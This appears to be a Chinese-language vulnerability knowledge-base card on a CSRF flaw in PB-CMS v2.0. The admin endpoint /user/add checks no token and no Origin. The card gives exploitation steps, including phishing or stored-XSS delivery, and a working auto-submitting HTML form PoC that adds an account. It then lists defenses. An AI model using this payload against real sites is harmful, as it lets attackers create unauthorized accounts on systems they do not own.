---
id: web-generic-csrf-pbcms-admin-user-add-no-token
title: PB-CMS v2.0 后台新增用户 /user/add 无 CSRF Token，跨站表单诱导已登录管理员即可添加账号
type: scenario
domain: web
path: web/generic/csrf
technique: pbcms-admin-user-add-csrf
tags:
- java
- spring-boot
- shiro
- cms
- csrf
- admin
- add-user
- source-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: PB-CMS v2.0
verification:
  verified_by: V1037
  verified_at: '2026-12-10T10:38:29+08:00'
  notes: 已对照原文全文与全部 25 张图核对：新增用户对话框（图21）、POST /user/add 无 token 的字段 userId/username/password/confirmPassword/email/phone/sex/age（图22，已修正原理行误写 user_id）、跨站自动提交表单（图23）、响应添加用户成功（图24）、用户列表出现 test 且角色为空（图25）均一致；PB-CMS v2.0 为原文标题明确版本，affected_versions 已正确设置；无来源泄漏
url: /docs/web/generic/csrf/web-generic-csrf-pbcms-admin-user-add-no-token/
draft: false
kb_aliases:
- PB-CMS CSRF
- 瀑布CMS 添加用户 CSRF
- /user/add 无 token
- 后台跨站新增用户
---

## 一句话结论

PB-CMS v2.0 后台「权限管理 → 用户管理 → 新增」提交的 `POST /user/add` 无任何 CSRF Token，服务端只凭会话 Cookie 识别管理员、不校验请求来源；攻击者构造自动提交的跨站表单诱导已登录后台的管理员访问，即以管理员身份新建一个账号（原文实测新增用户 `test` 并出现在用户列表）。

## 原理

- **接口与字段**：添加用户为 `POST http://target:8080/user/add`，`Content-Type: application/x-www-form-urlencoded`，请求体为 `userId=&username=test&password=test&confirmPassword=test&email=123%40qq.com&phone=13333333333&sex=1&age=11`。用户名、口令、邮箱等全部由请求方指定。
- **为什么跨站能成功**：PB-CMS 使用 Spring Boot + Shiro，后台身份只靠浏览器携带的 `JSESSIONID` 识别；该接口参数中没有 token/验证码/二次确认字段，文章确认「代码中没有 csrf 的防护」，服务端既不校验 CSRF Token 也不校验 `Referer`/`Origin`。跨站表单 POST 默认（`application/x-www-form-urlencoded`）属于简单请求，浏览器会自动携带目标域 Cookie，后端无法与管理员本人操作区分。
- **危害边界**：原文实测新增账号 `test`（邮箱 123%40qq.com）出现在用户列表，角色列为空——即该 PoC 直接效果是「未授权创建普通账号」，尚需管理员另行「分配角色」才能获得后台权限；危害取决于目标是否给新用户默认角色/默认口令可登录的受限后台面，因此按中危记录，不夸大为直接提权。

## 触发条件

- 目标为 PB-CMS v2.0，后台 `/user/add` 接口未加 CSRF Token、未校验 `Origin`/`Referer`；
- 管理员当前已登录后台且会话有效，并访问了攻击者控制或可投放的页面；
- 浏览器未通过 `SameSite=Lax/Strict` 阻断跨站携带会话 Cookie（原文 2025 年测试环境成立）。

## 利用步骤

1. 登录后台，在「权限管理 → 用户管理 → 新增」填写表单并提交，用 Burp 抓取 `POST /user/add` 请求，记录字段名。
2. 用 Burp「CSRF PoC generator」或手工构造自动提交表单，字段取 `userId`、`username`、`password`、`confirmPassword`、`email`、`phone`、`sex`、`age`。
3. 将 HTML 放到攻击者站点/钓鱼页，诱导已登录后台的管理员打开（可配合存储型 XSS 投放）。
4. 管理员浏览器以自身会话提交，响应 `{"status":200,"msg":"添加用户成功","data":null}`，用户列表出现新账号。
5. 若新账号具备默认权限/后续被分配角色，攻击者可进一步登录后台利用。

## PoC

```html
<html>
<body>
<form action="http://target:8080/user/add" method="POST" name="form1">
  <input type="hidden" name="userId" value=""/>
  <input type="hidden" name="username" value="test"/>
  <input type="hidden" name="password" value="test"/>
  <input type="hidden" name="confirmPassword" value="test"/>
  <input type="hidden" name="email" value="123%40qq.com"/>
  <input type="hidden" name="phone" value="13333333333"/>
  <input type="hidden" name="sex" value="1"/>
  <input type="hidden" name="age" value="11"/>
  <input type="submit" value="Submit request"/>
</form>
<script>history.pushState('', '', '/');</script>
</body>
</html>
```

原文访问该 PoC 后返回「添加用户成功」，用户列表新增 `test`（123%40qq.com）。

## 变体与关联

- 同一后台其他状态变更接口（编辑/删除用户、角色分配、站点设置等）若同样无 Token，可用同一套跨站表单手法触发；本文只实测新增用户。
- 与库内 `web-generic-csrf-bagecms-admin-create-no-token-add-super-admin` 对比：同为「后台新增账号接口无 CSRF Token」，但 BageCMS 为 PHP/Yii、参数为 `Admin[$group_id]=1` 且直接创建超级管理员；本卡为 PB-CMS（Java/Spring Boot + Shiro）、`/user/add` 字段结构不同且实测只创建普通账号，产品、技术栈与影响均不同。
- 与库内 `web-generic-csrf-missing-token-state-changing-endpoint` 通用卡为同类基线：本卡给出 PB-CMS 的具体端点与字段。

## 检测与防御

- 所有后台状态变更接口加与会话绑定的一次性 CSRF Token，并校验 `Origin`/`Referer`；会话 Cookie 设置 `SameSite=Lax/Strict`、`HttpOnly`。
- 新增用户等敏感操作要求重新输入当前口令或二次认证；新账号默认无角色/最低权限并需审批。
- 审计日志对「会话 IP/UA 突变后立即新增用户」告警。
